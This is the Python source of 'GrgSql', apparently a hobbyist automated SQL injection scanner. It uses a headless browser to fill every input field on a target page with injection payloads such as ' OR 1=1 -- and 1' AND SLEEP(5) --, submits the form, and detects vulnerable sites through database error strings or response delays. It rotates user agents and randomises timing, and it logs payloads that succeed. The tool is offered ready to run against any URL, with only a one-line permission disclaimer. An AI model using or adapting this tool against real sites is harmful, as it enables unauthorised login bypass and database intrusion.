import time
import random
import os
from playwright.sync_api import sync_playwright

# ==========================================
# CONFIGURATION & LISTS
# ==========================================
ERROR_SIGNATURES = [
    "sql syntax", "mysql_fetch", "pg_query", "unclosed quotation mark",
    "ora-", "sqlite", "jdbc", "syntax error at or near", "microsoft ole db",
    "syntax error", "unterminated string", "quoted string not properly terminated"
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
]

class GrgSql:
    def __init__(self, target_url, payload_file="payloads.txt"):
        self.target_url = target_url
        self.payload_file = payload_file
        self.payloads = self.load_payloads()
        self.baseline_time = 0.0
        self.findings = []

    def load_payloads(self):
        """Loads payloads from the external text file."""
        if not os.path.exists(self.payload_file):
            print(f"[-] ERROR: File '{self.payload_file}' not found. Creating a default one.")
            with open(self.payload_file, "w") as f:
                f.write("'\n' OR 1=1 --\nadmin' --\n1' AND SLEEP(5) --")
            return ["'", "' OR 1=1 --", "admin' --", "1' AND SLEEP(5) --"]
        
        with open(self.payload_file, "r", encoding="utf-8") as f:
            payloads = [line.strip() for line in f if line.strip()]
        
        print(f"[+] Successfully loaded {len(payloads)} payloads.")
        return payloads

    def save_finding(self, message, payload):
        print(f"\n{message}\n")
        self.findings.append(message)
        with open("successful_payloads.txt", "a") as f:
            f.write(f"URL: {self.target_url} | Payload: {payload} | Info: {message}\n")

    def get_random_headers(self):
        return {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5"
        }

    def measure_baseline(self, page):
        """Measures normal page load time to avoid Time-Based false positives."""
        print("[*] Measuring baseline response time...")
        times = []
        for _ in range(3):
            try:
                start = time.time()
                page.goto(self.target_url, wait_until="domcontentloaded", timeout=30000)
                times.append(time.time() - start)
            except:
                pass
            time.sleep(1)
        
        self.baseline_time = sum(times) / len(times) if times else 2.0
        print(f"    [+] Baseline established: {self.baseline_time:.2f} seconds.\n")

    def extract_inputs(self, page):
        """Finds all text/password inputs on the page, even if they don't have a <form> tag."""
        inputs = page.locator("input:not([type='submit']):not([type='button']):not([type='checkbox']):not([type='radio']):not([type='hidden']), textarea")
        count = inputs.count()
        
        field_names = []
        for i in range(count):
            name = inputs.nth(i).get_attribute("name") or inputs.nth(i).get_attribute("id") or f"field_{i}"
            field_names.append(name)
            
        return inputs, count, field_names

    def run(self):
        # --- ICONIȚA ASCII GRGSQL ---
        banner = r"""
 $$$$$$\                       $$$$$$\            $$\ 
$$  __$$\                     $$  __$$\           $$ |
$$ /  \__| $$$$$$\   $$$$$$\  $$ /  \__| $$$$$$\  $$ |
$$ |$$$$\ $$  __$$\ $$  __$$\ \$$$$$$\  $$  __$$\ $$ |
$$ |\_$$ |$$ |  \__|$$ /  $$ | \____$$\ $$ /  $$ |$$ |
$$ |  $$ |$$ |      $$ |  $$ |$$\   $$ |$$ |  $$ |$$ |
\$$$$$$  |$$ |      \$$$$$$$ |\$$$$$$  |\$$$$$$$ |$$ |
 \______/ \__|       \____$$ | \______/  \____$$ |\__|
                    $$\   $$ |                $$ |    
                    \$$$$$$  |                $$ |    
                     \______/                 \__|    
        """
        print(banner)
        print("="*65)
        print(f"  Target: {self.target_url}")
        print(f"  Payloads loaded: {len(self.payloads)} | Headless Mode: ON")
        print("="*65 + "\n")

        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page()
            
            page.set_extra_http_headers(self.get_random_headers())

            # 1. Measure Baseline
            self.measure_baseline(page)

            # 2. Find Inputs
            try:
                page.goto(self.target_url, wait_until="domcontentloaded", timeout=30000)
                time.sleep(3) 
            except Exception as e:
                print(f"[-] Failed to load target: {e}")
                browser.close()
                return

            inputs_locator, input_count, field_names = self.extract_inputs(page)

            if input_count == 0:
                print("[-] No input fields found on this page. Exiting.")
                browser.close()
                return

            print(f"[+] Found {input_count} input fields: {field_names}")
            print("[*] Starting attack phase...\n")

            # 3. Attack Loop
            for index, payload in enumerate(self.payloads, 1):
                # AICI AM MODIFICAT: Acum afișează fiecare payload testat
                print(f"    [*] Testing payload {index}/{len(self.payloads)}: {payload[:30]}...")

                try:
                    page.goto(self.target_url, wait_until="domcontentloaded", timeout=30000)
                    time.sleep(0.5)

                    inputs_locator = page.locator("input:not([type='submit']):not([type='button']):not([type='checkbox']):not([type='radio']):not([type='hidden']), textarea")
                    current_count = inputs_locator.count()

                    if current_count == 0:
                        continue

                    for i in range(current_count):
                        try:
                            inputs_locator.nth(i).fill(payload)
                        except:
                            pass 

                    start_time = time.time()
                    
                    submit_btn = page.locator("button[type='submit'], input[type='submit']")
                    if submit_btn.count() > 0:
                        try:
                            submit_btn.first.click(timeout=2000)
                        except:
                            inputs_locator.nth(current_count - 1).press("Enter")
                    else:
                        inputs_locator.nth(current_count - 1).press("Enter")

                    page.wait_for_timeout(4000)
                    elapsed = time.time() - start_time

                    html_content = page.content().lower()

                    # --- DETECTION LOGIC ---
                    error_found = False
                    for err in ERROR_SIGNATURES:
                        if err in html_content:
                            self.save_finding(f"[!!!] VULNERABLE (Error-Based) at {self.target_url} | Error: {err}", payload)
                            error_found = True
                            break

                    is_time_payload = any(x in payload.lower() for x in ["sleep", "waitfor", "benchmark", "pg_sleep"])
                    if is_time_payload and (elapsed > self.baseline_time + 2.5):
                        self.save_finding(f"[!!!] VULNERABLE (Time-Based) | Took {elapsed:.2f}s (Baseline: {self.baseline_time:.2f}s)", payload)

                except Exception:
                    pass

                time.sleep(random.uniform(0.5, 1.5))

            browser.close()

        print("\n" + "="*65)
        print("  SCAN COMPLETE")
        print("="*65)
        if self.findings:
            print(f"[!] Found {len(self.findings)} vulnerabilities. Check 'successful_payloads.txt'.")
        else:
            print("[+] No vulnerabilities found.")

if __name__ == "__main__":
    print("\nDISCLAIMER: Only use on systems you own or have explicit permission to test.\n")
    
    while True:
        target = input("[?] Enter target URL for GrgSql (or 'exit' to quit): ").strip()
        if target.lower() == 'exit':
            break
            
        if not target.startswith(("http://", "https://")):
            target = "http://" + target

        scanner = GrgSql(target)
        scanner.run()